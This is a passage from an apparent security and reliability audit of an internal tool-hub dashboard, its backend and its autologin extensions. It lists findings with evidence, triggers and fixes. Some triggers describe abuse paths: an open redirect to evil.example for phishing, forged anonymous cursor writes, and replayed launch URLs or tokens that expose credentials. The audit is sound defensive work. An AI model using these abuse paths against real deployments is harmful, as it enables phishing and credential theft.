**Severity:** medium · **Confidence:** possible · **Category:** bug · **CWE:** CWE-362  
**Where:** `backend/providers/freepik/normalization.py:672` — Provider Capture APIs (backend) · **Exposure:** authenticated · **Effort:** M
**Also at:** `backend/providers/freepik/router.py:176-186`, `backend/providers/heygen/normalization.py:736`, `backend/providers/chatgpt/normalization.py:668-700`

**Evidence**
```python
except Exception:
    savepoint.rollback()
    stats['errors'] += 1
    logger.exception('... skipped this cycle, harmless if lost to a concurrent normalize of the same creation_id', event.id)
```
**Trigger:** A new creation_id's 'processing' snapshot and its 'completed' snapshot (carrying creditLedgerTotals) are normalized concurrently by two requests. The completed one loses on ux_freepik_generations_creation_id and is rolled back. Only newly created events are ever normalized, and no sweep retries.

**Impact:** The 'converges on newest state' invariant fails. The generation stays 'processing' with no credits and drops out of credit and usage reports until someone runs a manual backfill.

**Fix:** On IntegrityError, re-lookup and apply the event as an update in a new savepoint. Add normalized_at to capture events plus a periodic re-normalize sweep for NULL rows.

**Verify:** Two-session concurrency test: the final status is 'completed' and credits_charged is set.

**Adversarial check:** confirmed — normalization.py:672-676 rolls back and drops the event, and no sweep re-normalizes it. Plausible, not reproduced.

---

#### REL-005 · asyncio.wait_for around to_thread does not stop timed-out mirror sweeps: they keep running, overlap the next cycle and re-process the same 'pending' rows
**Severity:** medium · **Confidence:** likely · **Category:** reliability · **CWE:** CWE-662  
**Where:** `backend/main.py:428` — Provider Capture APIs (backend) · **Exposure:** internal · **Effort:** M
**Also at:** `backend/main.py:454-460`, `backend/main.py:480-486`, `backend/main.py:507-513`, `backend/providers/freepik/asset_mirror.py:195-201`

**Evidence**
```python
stats = await asyncio.wait_for(
    asyncio.to_thread(_run_freepik_asset_mirror_cycle, ...25),
    timeout=max(30, _int_env('FREEPIK_ASSET_MIRROR_TIMEOUT_SECONDS', 180)))
```
**Trigger:** 25 rows x candidates x (20 s timeout + 0.4 s pacing) + uploads exceeds 180 s when a CDN is slow or returns 403s. The TimeoutError is logged, but the thread continues, and 300 s later a new thread selects the same still-pending rows (no claim or lease).

**Impact:** Duplicate downloads and uploads (orphan R2 objects, extra CDN hits that trip the WAF). Threads pile up in the default executor (about 5 workers on 1 CPU), which the outbox, sheets, telegram and report loops share, so notifications stall.

**Fix:** Claim rows with UPDATE ... SET status='in_progress' WHERE id IN (SELECT ... FOR UPDATE SKIP LOCKED LIMIT n), plus a reaper for stale claims. Enforce a time budget inside the loop. Use a dedicated executor.

**Verify:** Set the timeout to 30 s with a slow URL: no row is mirrored twice, and the thread count stays bounded.

**Adversarial check:** confirmed — main.py:427-433 uses wait_for around to_thread, which cannot cancel the thread, and asset_mirror.py:195-201 selects pending rows without claiming them. With 2 workers it already runs twice (ARCH-002).

---

#### ARCH-003 · Schema is managed by four overlapping mechanisms with no version table; one 2.5k-line transaction issues 202 non-concurrent CREATE INDEX
**Severity:** medium · **Confidence:** confirmed · **Category:** architecture · **CWE:** CWE-1059  
**Where:** `backend/db_migrations.py:1546` — Data Layer & Migrations (backend) · **Exposure:** internal · **Effort:** L
**Also at:** `backend/run_db_migrations.py:1`, `backend/main.py:562`, `backend/utils/lazy_tables.py:36`, `backend/routers/extension_release_router.py:354`, `backend/routers/direct_signin_router.py:33`, `backend/state_machines/persist.py:43`, `backend/db_migrations.py:190-193 _pg_add_column_if_missing check-then-ALTER`, `backend/db_migrations.py:486-497 backfill UPDATEs inside the same transaction`, `backend/main.py:558-569 startup sync (on by default outside production)`, `backend/database_config.py:236-240 sweeps may hold transactions up to 5 min`

**Evidence**
```python
with engine.begin() as conn:
    _ensure_postgres_schema(conn)   # 202 CREATE INDEX, 4 CONCURRENTLY
# plus Base.metadata.create_all, providers/*/migrations.py (3.7k lines) and lazy create_tables() in 7 request-path modules
```
**Trigger:** Deploy runs run_db_migrations.py while the old workers still serve traffic; a new index on generation_records or a capture-event table takes a SHARE lock for the whole build and blocks every capture INSERT. run_db_migrations.py records a 2026-08-16 outage where flow/elevenlabs tables were never created.

**Impact:** Invariant 'schema matches code after deploy' is best-effort: no record of what ran, ordering by hand, DDL on first request, and table locks during deploy. Gets worse as data grows.

**Fix:** Adopt Alembic with a baseline revision from the current schema; move lazy create_tables and provider migrations into revisions; use op.create_index(..., postgresql_concurrently=True) outside a transaction for large tables; run migrations once in deploy only and remove startup/request-path DDL.

**Verify:** alembic upgrade head on an empty DB and on a prod snapshot produce the same pg_dump --schema-only; time an index build on a prod-sized copy with a concurrent insert loop and confirm no blocked inserts.

**Adversarial check:** confirmed — db_migrations.py runs 202 CREATE INDEX inside engine.begin(). _skip_existing_index (1546-1551) skips indexes that already exist, so the locking risk applies only to new indexes, but the design issue stands.

**Merged duplicates:** REL-004 (bugs-A): Schema migration runs as one long transaction with no lock_timeout or advisory lock

---

#### ARCH-005 · Duplicated client code: two ~87k-line extension trees and 11 near-identical task-modal content scripts
**Severity:** medium · **Confidence:** confirmed · **Category:** maintainability · **CWE:** CWE-1041  
**Where:** `browser-extension/tool-hub-autologin-updater-test/content-flow-task-modal.js:1` — Extension Capture Scripts (frontend) · **Exposure:** internal · **Effort:** L
**Also at:** `browser-extension/tool-hub-autologin/manifest.json:1`, `browser-extension/tool-hub-autologin-updater-test/manifest.json:1`, `browser-extension/tool-hub-autologin-updater-test/content-elevenlabs-task-modal.js:1`, `browser-extension/tool-hub-autologin-updater-test/content-suno-task-modal.js:1`, `browser-extension/tool-hub-autologin-updater-test/content-kling-task-modal.js:1`, `browser-extension/tool-hub-autologin-updater-test/content-heygen-task-modal.js:1`, `backend/providers/freepik/capture.py:1`, `backend/providers/heygen/capture.py:1`

**Evidence**
```js
11 content-*-task-modal.js (5,931 lines) are 75-92% identical to each other (difflib); diff -rq tool-hub-autologin tool-hub-autologin-updater-test = 45 differing/missing files; tool-hub-autologin/* is still in the top-15 git hot spots
```
**Trigger:** A fix to task-modal ownership/ticket handling or capture batching has to be applied 11 times (plus the old tree); the copies already drift (grammarly 0.75, freepik 0.84).

**Impact:** Bugs fixed in one tool's copy stay in the others, which feeds the per-provider capture defects in ARCH-04; review and test surface multiplies.

**Fix:** One content-task-modal.js parameterised by a per-tool config object (selectors, provider slug, capture endpoint) registered from the manifest; archive the old tool-hub-autologin tree once v0.1.91 installs are forced up (Extension Release force-update exists). Same for backend capture.py: one generic ingest_capture_event(model, ...).

**Verify:** After merging, run the existing extension smoke tests (tests/*.js) per tool; compare jscpd duplication % for browser-extension/tool-hub-autologin-updater-test before/after.

**Adversarial check:** confirmed — The duplicated trees and task-modal scripts exist as described; maintainability.

---

#### ARCH-001 · Ten long-running background sweeps share the API process and asyncio's small default thread pool with request-path work _(verifier changed severity from high)_
**Severity:** medium · **Confidence:** likely · **Category:** architecture · **CWE:** CWE-400  
**Where:** `backend/main.py:675` — App Core & Background Jobs (backend) · **Exposure:** internal · **Effort:** L
**Also at:** `backend/main.py:228`, `backend/main.py:348`, `backend/main.py:374`, `backend/main.py:391`, `backend/main.py:406`, `backend/main.py:428`, `backend/main.py:454`, `backend/main.py:480`, `backend/main.py:533`, `backend/routers/it_tools_router.py:4427`, `backend/routers/it_tools_router.py:3375`, `backend/routers/tasks_router.py:615` (+5 more in findings.json)

**Evidence**
```python
stats = await asyncio.wait_for(asyncio.to_thread(_run_freepik_asset_mirror_cycle, ...), timeout=...180)
# main.py:247: 'On timeout wait_for() only abandons the *await* - Python cannot cancel a thread, so the worker keeps running.'
otp = await asyncio.to_thread(fetch_otp_from_gmail, ..., otp_poll_timeout_sec)  # up to 60 s
```
**Trigger:** Default executor = min(32, cpu_count+4) threads (6 on a 2-vCPU droplet). 4 mirror sweeps (25 rows x up to 3 candidate URLs x 20 s timeout + 0.4 s pacing, so a slow CDN can run past its wait_for and past the next tick), sheets poll, report PDFs, outbox, web-push sends, extension OTP IMAP polls (60 s each) and the presence-websocket auth all queue on the same pool.

**Impact:** Saturates: asyncio default ThreadPoolExecutor (~6 threads/worker). Breaks at: ~6 concurrent OTP sign-ins, or one slow-CDN mirror cycle overlapping the next tick. Because: an abandoned-but-running mirror thread plus the next tick's thread both hold slots; once full, web-push delivery, presence-socket auth and OTP fetches stall for minutes. Abandoned mirror threads also re-select still-pending rows, duplicating fetches inside one worker. A deploy restart kills in-flight sweeps mid-row.

**Fix:** Short term: give sweeps their own ThreadPoolExecutor(max_workers=2, thread_name_prefix='sweeps') via loop.run_in_executor, skip a tick while the previous cycle's future is still running, and give OTP/IMAP its own bounded executor. Proper fix: move sweeps out of the web process into one worker.py (PM2 app with instances: 1 / Render background worker) driven by a DB-backed queue or the lease helper from ARCH-01; the API only enqueues.

Correction from verification: Fix is fine. The cheapest correct step is a dedicated ThreadPoolExecutor(max_workers=4) passed via loop.run_in_executor for the sweeps, plus a separate small executor for IMAP OTP polls. Do not shrink the default executor; that would make web-push worse.

**Verify:** Log loop._default_executor._work_queue.qsize() every 10 s; point the Freepik mirror at a local slow server (sleep 25 s) and fire 6 concurrent POST /api/it-tools/extension/otp; observe web push and presence ws auth latency before/after.

**Adversarial check:** downgraded — Real, but the 6-thread figure and the overlap are overstated. FastAPI runs sync handlers on the AnyIO 40-token limiter, not the asyncio default executor. Only the to_thread users share that executor: about 10 sweeps, OTP/auth-link IMAP polls (it_tools_router.py:4427,4549), presence (3375-3418) and web-push sends (tasks_router.py:615). The default size is min(32, os.cpu_count()+4), and inside Rend…

**Merged duplicates:** PERF-001 (bugs-A): One small default asyncio executor is shared by 9 long background sweeps, web-push fan-out and reque…

---

### Low (57)

#### SEC-042 · Login reveals account state and deletion reason before the password is checked
**Severity:** low · **Confidence:** confirmed · **Category:** security · **CWE:** CWE-204  
**Where:** `backend/routers/auth_router.py:864` — Auth & Sessions (backend) · **Exposure:** public · **Effort:** S
**Also at:** `backend/routers/auth_router.py:875`

**Evidence**
```python
if user.is_deleted:
    raise HTTPException(status_code=401, detail={"code": "ACCOUNT_DELETED", ..., "reason": user.deleted_reason, ...})
if not _is_allowed_company_email(user.email):
    raise HTTPException(status_code=403, ...)
# verify_password only after these
```
**Trigger:** POST /api/auth/login with a known email and any password returns ACCOUNT_DELETED with the admin's free-text reason (or 403 for a legacy off-domain account), while unknown emails return 'Invalid email or password'.

**Impact:** User enumeration and disclosure of internal HR notes (deletion reasons) to unauthenticated callers.

**Fix:** Verify the password first. Return the specific deleted or inactive detail only after a correct password, and never include deleted_reason without authentication.

**Verify:** Test: deleted account + wrong password -> generic 401.

---

#### SEC-046 · Open redirect on /api/files/open, /thumbnail and /download for any http(s) URL
**Severity:** low · **Confidence:** confirmed · **Category:** security · **CWE:** CWE-601  
**Where:** `backend/routers/upload.py:613` — File Upload & Storage (backend) · **Exposure:** public · **Effort:** S
**Also at:** `backend/routers/upload.py:630`, `backend/routers/upload.py:703`

**Evidence**
```python
if url and (url.startswith("http://") or url.startswith("https://")):
    return RedirectResponse(url=url, status_code=307)
```
**Trigger:** https://<api-domain>/api/files/open?url=https://evil.example/login sent in a phishing message; the victim sees the company API domain.

**Impact:** Phishing through a trusted company domain. It also bypasses URL allowlists (e.g. chat link previews) that trust the API host.

**Fix:** Redirect only to hosts on an allowlist (the provider CDNs actually stored on generation rows), or look the URL up in the DB instead of trusting the query param; otherwise return 404.

**Verify:** GET /api/files/open?url=https://evil.example returns 404; a known provider CDN URL still redirects.

---

#### SEC-048 · Auto-login URL /launch/TICKET is an unauthenticated, replayable bearer link that renders the plaintext password
**Severity:** low · **Confidence:** confirmed · **Category:** security · **CWE:** CWE-598  
**Where:** `backend/routers/it_tools_router.py:5959` — IT Tools Vault & Extension Sessions (backend) · **Exposure:** public · **Effort:** S
**Also at:** `backend/routers/it_tools_router.py:5133`, `backend/routers/it_tools_router.py:1804`

**Evidence**
```python
@router.get("/launch/{ticket}", response_class=HTMLResponse)
def launch_with_ticket(ticket: str, db: Session = Depends(get_operational_db)):
    payload = _decode_ticket(ticket)   # 60s exp, not single-use
    ...
    return HTMLResponse(content=_render_auto_login_page(tool, credential), ...)
```
**Trigger:** The ticket sits in the URL path, so it lands in Render, Cloudflare and proxy access logs and in browser history. Anyone who replays the URL within 60 seconds (any number of times) gets an HTML page with the decrypted username and password in hidden inputs, with no session required.

**Impact:** A short window, but the credential is exposed to anyone who can read request logs or the URL in that window. It is not bound to the requesting browser.

**Fix:** Make the ticket single-use (store a jti in Redis or the DB and delete it on first use), require the session cookie to match ticket.userId, and prefer POSTing the ticket in a body rather than the path.

**Verify:** Request the same launch URL twice -> second call 410.

---

#### SEC-050 · Unauthenticated /sync/cursor writes: anyone can overwrite reconciliation cursors for any credential_id
**Severity:** low · **Confidence:** confirmed · **Category:** security · **CWE:** CWE-306  
**Where:** `backend/providers/freepik/router.py:244` — Provider Capture APIs (backend) · **Exposure:** public · **Effort:** S
**Also at:** `backend/providers/heygen/router.py:228`, `backend/providers/higgsfield/router.py:227`, `backend/providers/envato/router.py:311`, `backend/providers/freepik/sync.py:59`

**Evidence**
```python
except HTTPException:
            run_by_user_id = None          # failed auth is ignored
    if not credential_id: raise HTTPException(400, ...)
    cursor = report_sync_progress(db, credential_id=credential_id, ..., status=payload.status, error=payload.error, ...)
```
**Trigger:** Anonymous POST /api/providers/freepik/sync/cursor with credential_id=7, last_synced_page=999999, is_full_reconciliation=true and an arbitrary error string. get_or_create_cursor also creates rows for arbitrary ids.

**Impact:** Anyone can forge the admin-facing sync status, last_full_reconciliation_at and error text, hiding that reconciliation never ran. Today only admins read the cursors, so the impact is on the integrity of monitoring data.

**Fix:** Make actor resolution mandatory (raise on HTTPException instead of continuing) and verify the credential belongs to the tool and is assigned to that actor.

**Verify:** pytest: POST /sync/cursor without a ticket returns 401/403.

---

#### BUG-021 · Login is retried automatically on 429 and timeouts
**Severity:** low · **Confidence:** confirmed · **Category:** reliability · **CWE:** CWE-799  
**Where:** `my-dashboard/src/services/api.js:219` — Frontend Auth & API Client (frontend) · **Exposure:** public · **Effort:** S

**Evidence**
```js
const isRetryableStatus = !status || status === 408 || status === 429 || status >= 500;
...
await sleep(AUTH_LOGIN_RETRY_BASE_DELAY_MS * (attempt + 1));
```
**Trigger:** The backend is rate-limiting a user (429), or a login took longer than 15 s but committed: the client re-POSTs the password 2 more times within about 2.7 s.

**Impact:** One click becomes 3 attempts against the login rate limiter, so users lock themselves out sooner. A slow login that succeeded on the server creates extra sessions, and the server's Retry-After is ignored.

**Fix:** Never retry 429 (show the Retry-After wait instead). Retry only on network errors where no request was sent (ERR_NETWORK), not on ECONNABORTED timeouts.

**Verify:** Mock /api/auth/login to return 429: exactly 1 request is sent and the UI shows the wait message.

---

#### LEAK-008 · Raw storage/boto exception text returned to unauthenticated callers
**Severity:** low · **Confidence:** confirmed · **Category:** leak-secret · **CWE:** CWE-209  
**Where:** `backend/routers/upload.py:588` — File Upload & Storage (backend) · **Exposure:** public · **Effort:** S
**Also at:** `backend/routers/upload.py:483`, `backend/routers/upload.py:568`, `backend/routers/upload.py:611`, `backend/routers/upload.py:701`, `backend/routers/upload.py:757`

**Evidence**
```python
except Exception as exc:
    print(f"Upload error: {str(exc)}")
    raise HTTPException(status_code=500, detail=str(exc))
```
**Trigger:** Anonymous GET /api/files/download?path=nonexistent returns 500 with botocore text (bucket name, endpoint host, operation).

**Impact:** Reveals internal storage configuration and error internals (CWE-209), against main.py own policy of returning only a reference code.

**Fix:** Log the exception on the server and return a generic message (404 for NoSuchKey, 502 otherwise).

**Verify:** GET a missing key returns 404 with a generic detail; the response body contains no botocore text or bucket name.

---

#### SEC-040 · Public /api/health and /api/system/status return raw exception text and internal counts; OpenAPI docs enabled in production
**Severity:** low · **Confidence:** confirmed · **Category:** leak-secret · **CWE:** CWE-209  
**Where:** `backend/main.py:1043` — App Core & Background Jobs (backend) · **Exposure:** public · **Effort:** S
**Also at:** `backend/main.py:1060`, `backend/main.py:1137`, `backend/main.py:1112`, `backend/main.py:764`

**Evidence**
```python
return f"unhealthy: {str(e)}"
redis_status = f"unhealthy: {str(e)}"
return {"status": "error", "error": str(e)}
# system_status: total_users, total_tasks, local_worker_sessions (no auth)
app = FastAPI(title=..., lifespan=lifespan)   # /docs, /redoc, /openapi.json on by default
```
**Trigger:** Unauthenticated GET /api/health during a DB outage returns the psycopg message (pooler host, DB user, SSL details); GET /api/system/status always returns user/task/session counts; GET /openapi.json maps all ~600 routes.

**Impact:** Breaks the invariant: internals stay behind auth. Reconnaissance aid; the crash handler already hides str(e) elsewhere.

**Fix:** Return only healthy/unhealthy and log details; put system/status behind require_admin; FastAPI(docs_url=None, redoc_url=None, openapi_url=None) when _is_production().

**Verify:** curl /openapi.json in prod and expect 404; simulate a DB failure and expect no exception text.

---

#### SEC-054 · WebSocket still accepts the session token in the query string (logged by uvicorn/nginx access logs)
**Severity:** low · **Confidence:** confirmed · **Category:** security · **CWE:** CWE-598  
**Where:** `backend/routers/tasks_router.py:359` — Tasks API (backend) · **Exposure:** authenticated · **Effort:** S

**Evidence**
```python
or websocket.query_params.get("session_token")
or websocket.query_params.get("session_id"),
```
**Trigger:** Any client (old extension/SPA builds) connecting with ?session_token=... writes the bearer token into every access-log line, as already seen in the committed logs.

**Impact:** Breaks the invariant: bearer tokens never appear in URLs/logs.

**Fix:** Remove the query-param fallback; the SPA uses the rmw-token subprotocol.

**Verify:** Connect with ?session_token= and expect close 1008.

---

#### SEC-056 · get_current_user_from_session (tasks, archive, activity, approvals) skips the session device-fingerprint check that permissions.get_current_user enforces
**Severity:** low · **Confidence:** confirmed · **Category:** security · **CWE:** CWE-287  
**Where:** `backend/routers/tasks_router.py:1759` — Tasks API (backend) · **Exposure:** authenticated · **Effort:** S
**Also at:** `backend/utils/permissions.py:73`, `backend/auth.py:311`, `backend/routers/activity_router.py:139`, `backend/routers/approvals.py:16`

**Evidence**
```python
return resolve_session_user(resolved_session_id, db, raise_on_missing=False)   # no session_fingerprint
# auth._validate_session_fingerprint: if token_fingerprint and expected_fingerprint and token_fingerprint != expected_fingerprint: raise
```
**Trigger:** A stolen session token replayed with a different User-Agent is refused by require_user/require_admin routes but accepted by every /api/tasks, /api/archive and /api/activity route.

**Impact:** Breaks the invariant: one session-validation rule for the whole API. Four copy-pasted auth helpers have drifted.

**Fix:** Replace the per-router get_current_user_from_session copies with one shared optional dependency passing create_session_fingerprint(request.headers user-agent).

**Verify:** Replay a token with a changed UA to /api/tasks/inbox and expect 401.

---

#### SEC-057 · Extension and usage tickets are put in the third-party tool URL's query string
**Severity:** low · **Confidence:** confirmed · **Category:** security · **CWE:** CWE-598  
**Where:** `my-dashboard/src/components/leftsidebar/compofleftsidebar/workspace/Tools.jsx:450` — Workspace Tools Launcher (frontend) · **Exposure:** authenticated · **Effort:** S

**Evidence**
```jsx
url.searchParams.set('rmw_extension_ticket', extensionTicket);
...
url.searchParams.set('rmw_usage_ticket', usageTrackingTicket);
... url.hash = params.toString();   // same values also in the fragment
```
**Trigger:** Launching Kling, Freepik and similar tools opens the vendor URL with ?rmw_extension_ticket=...&rmw_usage_ticket=..., so vendor server logs and analytics scripts reading location.href receive a 20-minute autofill ticket and a 24-hour usage ticket, both signed with the user's id.

**Impact:** Signed internal tokens leak to third parties. Redemption still needs a dashboard session (/extension/credential uses get_current_user), which limits impact, but the 24-hour usage ticket may let a capture be attributed to that user.

**Fix:** Pass tickets only through the fragment, which is never sent to servers, or only through the RMW_TOOL_HUB_EXTENSION_LAUNCH postMessage, which is already sent. Remove the searchParams.set calls once the extension is confirmed to read the hash.

**Verify:** Launch a tool and check the first network request to the vendor in DevTools: its URL has no rmw_ query parameters.

---

#### SEC-038 · RMW AI output link opens an external URL in a tab that keeps window.opener (reverse tabnabbing)
**Severity:** low · **Confidence:** confirmed · **Category:** security · **CWE:** CWE-1022  
**Where:** `my-dashboard/src/components/aiAssistant/AssistantMessageExtras.jsx:18` — AI Library, Sheets & Settings UI (frontend) · **Exposure:** authenticated · **Effort:** S

**Evidence**
```jsx
const tab = window.open('', '_blank');
...
if (tab) tab.location.href = data.url;
```
**Trigger:** Click an rmw-output:// link in an assistant answer. The provider page (a third-party CDN, or an attacker-supplied capture URL) loads with window.opener pointing at the dashboard and can set opener.location to a phishing login page.

**Impact:** Phishing of dashboard credentials. Breaks 'external pages get no opener handle'.

**Fix:** Set tab.opener = null before assigning tab.location, and validate data.url as http(s) (see SEC-G01).

**Verify:** Open the output, then run window.opener in the new tab console: it should be null.

---

#### BUG-010 · OTP / auth-link one-time ticket guard is racy, in-process, and purged before the ticket expires _(verifier changed severity from medium)_
**Severity:** low · **Confidence:** confirmed · **Category:** bug · **CWE:** CWE-367  
**Where:** `backend/routers/it_tools_router.py:4377` — IT Tools Vault & Extension Sessions (backend) · **Exposure:** authenticated · **Effort:** S
**Also at:** `backend/routers/it_tools_router.py:1691-1703`, `backend/routers/it_tools_router.py:67`, `backend/routers/it_tools_router.py:4468`, `backend/routers/it_tools_router.py:4511,4586`, `backend/routers/it_tools_router.py:1692`, `backend/routers/it_tools_router.py:4511`, `backend/routers/it_tools_router.py:4586`

**Evidence**
```python
if extension_ticket in _otp_consumed_tickets: raise 409
... otp = await asyncio.to_thread(fetch_otp_from_gmail, ..., otp_poll_timeout_sec, ...)
_otp_consumed_tickets[extension_ticket] = time.monotonic()   # purged after 600 s; ticket TTL 1200 s
```
**Trigger:** (a) Two /extension/otp calls with one ticket during the 60 s IMAP poll both pass the check. (b) The same ticket replayed 11 to 19 minutes after use passes, because the entry is purged at 10 minutes but the ticket is valid for 20. (c) Restarts and multiple workers lose the dict.

**Impact:** The 'one OTP per launch' invariant fails. A shared login code can be fetched again after the launcher used it, and IMAP load doubles.

**Fix:** Mark consumption atomically before polling, in Redis (SET NX EX ttl) or a DB table with ON CONFLICT DO NOTHING RETURNING. Keep the entry until the ticket's exp.

Correction from verification: Also bind the ticket user and tool to current_user before the IMAP poll.

**Verify:** Concurrent test with mocked IMAP: one 200 and one 409. Replay at t+11 min with freezegun: 409.

**Adversarial check:** downgraded — The race and the 600 s purge against the 1200 s TTL are real, but a replay only gives the same entitled user another OTP for a tool they can simply relaunch (the 409 text says so). No privilege is gained.

**Merged duplicates:** SEC-049 (security-A): OTP and auth-link 'single use per launch' state is a per-process dict

---

#### BUG-013 · Capture-event idempotency key includes a nullable credential_id, so the unique index does not dedupe events whose credential could not be resolved (11 providers) _(verifier changed severity from medium)_
**Severity:** low · **Confidence:** confirmed · **Category:** bug · **CWE:** CWE-694  
**Where:** `backend/providers/freepik/models.py:80` — Provider Capture APIs (backend) · **Exposure:** authenticated · **Effort:** S
**Also at:** `backend/providers/freepik/capture.py:194-203,270-280`, `backend/providers/freepik/router.py:121-127`, `backend/providers/chatgpt/models.py:118`, `backend/providers/heygen/models.py:79`, `backend/providers/elevenlabs/models.py:95`, `backend/providers/envato/models.py:76`, `backend/providers/epidemicsound/models.py:97`, `backend/providers/flow/models.py:80`, `backend/providers/grammarly_docs/models.py:58`, `backend/providers/higgsfield/models.py:67`, `backend/providers/splice/models.py:100`, `backend/providers/suno/models.py:79`

**Evidence**
```python
Index('ux_freepik_capture_events_credential_client_event_id', 'provider', 'credential_id', 'client_event_id', unique=True)
credential_id = Column(Integer, ForeignKey(...), index=True)  # nullable
```
**Trigger:** The credential resolves to None (no seat, or an unknown explicit id), and the extension flushes the same batch twice concurrently (a retry, or two tabs draining the shared queue). Postgres treats NULLs as distinct, so both INSERTs succeed and the IntegrityError fallback never fires.

**Impact:** 'Retry is a no-op' fails. Per-event rows that are never merged (FreepikSearchQuery, FreepikDownload, Envato/Epidemic/Splice downloads) are double-counted in reports.

**Fix:** PG15+: NULLS NOT DISTINCT. Otherwise add a partial unique index (provider, client_event_id) WHERE credential_id IS NULL.

**Verify:** Insert two rows with NULL credential and the same client_event_id: expect IntegrityError on the second.

**Adversarial check:** downgraded — The pre-check (capture.py:194-203) already dedupes sequential retries via IS NULL. Only truly concurrent flushes with no credential slip through, and the normalized tables stay unique per provider id, so credits are not counted twice.

---

#### BUG-020 · Draft task-number sequence is read-modify-write without a lock; concurrent saves collide _(verifier changed severity from medium)_
**Severity:** low · **Confidence:** confirmed · **Category:** bug · **CWE:** CWE-362  
**Where:** `backend/task_helpers.py:189` — Tasks API (backend) · **Exposure:** authenticated · **Effort:** S
**Also at:** `backend/routers/drafts_router.py:167`, `backend/routers/drafts_router.py:224-227 returns 400 with raw str(exc)`, `backend/routers/tasks_router.py:4046-4050 same check-then-insert for create_task task_number`

**Evidence**
```python
seq = db.query(IdSequence).filter(IdSequence.sequence_key == key).first()
...
task_number = f"{seq.prefix}-{year}-{seq.next_value:05d}"
seq.next_value += 1
```
**Trigger:** Two users (or a double click) save drafts at once: both read next_value=N and build TASK-2026-0000N; the second commit violates tasks.task_number UNIQUE and the user gets HTTP 400 with the SQL error text. On Jan 1 both may also insert the IdSequence row.

**Impact:** Intermittent draft-save failures that leak DB error text; one increment lost.

**Fix:** Atomic increment: UPDATE id_sequences SET next_value = next_value + 1 WHERE sequence_key=:k RETURNING next_value - 1, seeded with INSERT ... ON CONFLICT DO NOTHING; or a Postgres SEQUENCE. In create_task retry on IntegrityError instead of pre-checking.

Correction from verification: Also stop returning raw str(exc) in drafts_router (a low information leak).

**Verify:** Save 20 drafts concurrently from threads: 20 distinct task numbers, no errors.

**Adversarial check:** downgraded — task_helpers.py:189-203 is a lost-update race (the ORM writes the literal value), but the result is one 400 on a double-click save, and a retry works.

---

#### LEAK-009 · 24-hour usage/extension tickets sent in query strings to /api/clients/active
**Severity:** low · **Confidence:** confirmed · **Category:** leak-secret · **CWE:** CWE-598  
**Where:** `backend/routers/clients_router.py:48` — Generation Records, AI Library & Data Export (backend) · **Exposure:** authenticated · **Effort:** S

**Evidence**
```python
@router.get("/active")
def list_active_clients_for_generation(
    request: Request,
    usage_ticket: Optional[str] = Query(None),
    extension_ticket: Optional[str] = Query(None),
```
**Trigger:** The extension calls GET /api/clients/active?usage_ticket=<ticket>, and the full URL is written to Render/Cloudflare access logs and any proxy logs.

**Impact:** Bearer tickets that stay valid for 24 h (USAGE_TRACKING_TICKET_TTL_SEC) and authenticate capture writes as that employee end up in logs that more people can read.

**Fix:** Accept tickets in a header (X-Usage-Ticket) or a POST body. Keep query support for now and update the extension to stop using it.

**Verify:** After the change, grep the access logs: no URL contains usage_ticket=.

---

#### MNT-002 · Client admin check accepts any position containing 'admin', unlike the server
**Severity:** low · **Confidence:** confirmed · **Category:** maintainability · **CWE:** CWE-602  
**Where:** `my-dashboard/src/hooks/usePermissions.js:65` — Frontend Auth & API Client (frontend) · **Exposure:** authenticated · **Effort:** S
**Also at:** `backend/routers/it_tools_router.py:2052-2057`

**Evidence**
```js
if (user?.isAdmin || position === 'admin' || position.includes('admin')) {
  roles.add('admin');
}
```
**Trigger:** A user whose position is, for example, Admin Assistant gets isAdmin=true in the SPA, so admin-only UI (Admin Queue button, admin card actions, capture metrics polling) renders. The server treats only is_admin, or position exactly equal to admin, as admin, so every call returns 403.

**Impact:** Not a privilege escalation: the backend enforces this (cross-checked on admin_router require_admin and _guard_super_admin). But users see broken admin screens and generate 403 noise, because the client and server define 'admin' differently.

**Fix:** Use only user.isAdmin and the roles the server sends in normalizeRoles, and drop the position substring heuristics.

**Verify:** Unit test: resolvePermissionSnapshot({position: 'Admin Assistant'}).isAdmin === false.

---

#### MNT-004 · Task handlers turn every exception into HTTP 400 with the raw exception text
**Severity:** low · **Confidence:** confirmed · **Category:** maintainability · **CWE:** CWE-209  
**Where:** `backend/routers/tasks_router.py:4359` — Tasks API (backend) · **Exposure:** authenticated · **Effort:** S
**Also at:** `backend/routers/tasks_router.py:6092-6094`, `backend/routers/tasks_router.py:6283-6285`, `backend/routers/tasks_router.py:6371-6373`, `backend/routers/drafts_router.py:224-227`

**Evidence**
```python
except Exception as exc:
    db.rollback()
    raise HTTPException(status_code=400, detail=str(exc))
```
**Trigger:** Pool saturation (ConnectionPoolSaturatedError or TimeoutError) or an IntegrityError inside create_task or a workflow action.

**Impact:** Transient capacity errors look like client errors (no Retry-After; the 503 handlers in main.py are bypassed), and SQL/constraint text reaches the browser.

**Fix:** Catch only domain errors; let SQLAlchemyError and ConnectionPoolSaturatedError reach the global handlers; map IntegrityError to 409 with a fixed message.

**Verify:** Monkeypatch a query to raise ConnectionPoolSaturatedError in create_task; expect 503 with Retry-After.

---

#### PERF-005 · Dashboard tab polls the service worker twice (3s and 5s) and writes sessionTokenSyncedAt to storage on every tick
**Severity:** low · **Confidence:** confirmed · **Category:** performance · **CWE:** CWE-400  
**Where:** `browser-extension/tool-hub-autologin-updater-test/content-dashboard.js:356` — Extension Background & Credentials (frontend) · **Exposure:** authenticated · **Effort:** S
**Also at:** `browser-extension/tool-hub-autologin-updater-test/content-dashboard.js:403-405`, `browser-extension/tool-hub-autologin-updater-test/background-main.js:518-520`

**Evidence**
```js
window.setInterval(pollForTokenChange, TOKEN_POLL_INTERVAL_MS); // 3000
...
window.setInterval(() => { syncSessionToken().catch(() => {}); }, 5000);
// background-main.js
nextValues.sessionTokenSyncedAt = Date.now();
```
**Trigger:** Keep N dashboard tabs open (hidden or not): each sends ~32 runtime messages/min, each doing a storage.local.get of 4 keys plus a storage.local.set; 5 tabs = ~160 wakes + writes per minute, forever.

**Impact:** MV3 service worker never idles; constant storage churn and storage.onChanged fan-out to every listening context; CPU/battery cost on every employee machine.

**Fix:** Keep one interval, skip when document.hidden, send only when the token changed or on focus/visibility/storage events, and in syncAuthContext write sessionTokenSyncedAt at most once per minute.

**Verify:** Service-worker DevTools: count TOOL_HUB_SYNC_AUTH_CONTEXT messages over 60s with 3 hidden dashboard tabs (expect ~0 after fix).

---

#### PERF-007 · Every tool launch takes a FOR UPDATE lock on the tool row, even for non-single-seat tools, held through decryption and audit insert
**Severity:** low · **Confidence:** confirmed · **Category:** performance · **CWE:** CWE-833  
